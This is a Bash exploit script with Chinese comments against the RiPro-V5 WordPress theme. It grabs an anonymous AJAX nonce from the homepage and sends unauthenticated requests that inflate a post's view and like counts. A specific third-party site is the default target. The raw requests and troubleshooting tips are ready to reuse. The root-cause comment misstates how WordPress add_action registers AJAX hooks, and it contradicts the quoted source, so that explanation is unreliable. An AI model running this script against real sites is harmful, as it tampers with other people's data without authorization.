#!/usr/bin/env bash
# RiPro-V5 (10.5) 未授权写入文章 post_meta 计数（views / likes）
# 前置：目标为 WordPress + RiPro-V5 主题；无需账号、无需 cookie
# 判据：返回 {"status":1,"msg":"views +1"} / {"status":1,"msg":"点赞成功"}
# 注意：属于写操作，只验证 1~2 次，勿批量循环（生产站会被刷量/拖慢）

TARGET="${1:-https://www.ljbh1027.xyz}"
POST_ID="${2:-1}"        # 站内任意文章 ID，可从首页链接或 sitemap 获取
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36'

echo "[*] target = $TARGET, post_id = $POST_ID"

# 1) 首页取匿名 nonce：页面内联脚本里 "ajax_nonce":"xxxxxxxxxx" (zb.ajax_nonce)
NONCE=$(curl -s --http1.1 -A "$UA" "$TARGET/" | grep -oE '"ajax_nonce"\s*:\s*"[a-zA-Z0-9]+"' | head -1 | grep -oE '[a-zA-Z0-9]+"$' | tr -d '"')
if [ -z "$NONCE" ]; then
  echo "[-] 未取到 nonce：确认站点为 RiPro-V5（首页搜 zb.ajax_nonce）或页面结构已变"
  exit 1
fi
echo "[+] anonymous nonce = $NONCE"

# 2) 视图计数 +1（update_post_meta -> 'views'）
curl -s --http1.1 -A "$UA" -X POST "$TARGET/wp-admin/admin-ajax.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "action=zb_add_post_views&nonce=${NONCE}&post_id=${POST_ID}"
echo

# 3) 点赞计数 +1（update_post_meta -> 'likes'）
curl -s --http1.1 -A "$UA" -X POST "$TARGET/wp-admin/admin-ajax.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "action=zb_add_like_post&nonce=${NONCE}&post_id=${POST_ID}"
echo

# ---- 复现要点 ----
# * 原始请求（http 报文形态）
#   GET / HTTP/1.1
#   Host: TARGET
#   -> 200，内联 JS 含 "ajax_nonce":"<REDACTED_NONCE>"
#
#   POST /wp-admin/admin-ajax.php HTTP/1.1
#   Host: TARGET
#   Content-Type: application/x-www-form-urlencoded
#
#   action=zb_add_post_views&nonce=<REDACTED_NONCE>&post_id=<任意文章ID>
#   -> {"status":1,"msg":"views +1"}
#
#   action=zb_add_like_post&nonce=<REDACTED_NONCE>&post_id=<任意文章ID>
#   -> {"status":1,"msg":"点赞成功"}
#
# * 源码判据（有源码/主题包时）
#   inc/template-ajax.php:
#     add_action('wp_ajax_add_post_views', ...);   add_action('wp_ajax_nopriv_add_post_views', ...);
#     add_action('wp_ajax_add_like_post', ...);    add_action('wp_ajax_nopriv_add_like_post', ...);
#   handler:
#     check_ajax_referer('zb_ajax','nonce');       // 只有 CSRF 级校验
#     $post_id = absint($_POST['post_id']);        // 无归属校验
#     update_post_meta($post_id,'views',$old+1);   // 无登录、无频率限制
#   注：add_action('add_post_views') 不传第 4 个 type 参数时，
#       WordPress 会同时挂 wp_ajax_ 与 wp_ajax_nopriv_，这是本漏洞的根因。
#
# * 失败常见原因
#   - 返回 {"status":0,...} 或 -1：nonce 过期（回首页重取）或被 CDN/WAF 拦截
#   - 返回 400：action 名不符（不同小版本命名可能不同，dump 首页 JS 里的 action 字符串）
#   - post_id 不存在时通常也返回 status:1（meta 可写孤儿行），但业务计数不可见
#   - 后台单独装了限制插件/固定 permalink 改到别的路径会改变 admin-ajax 地址
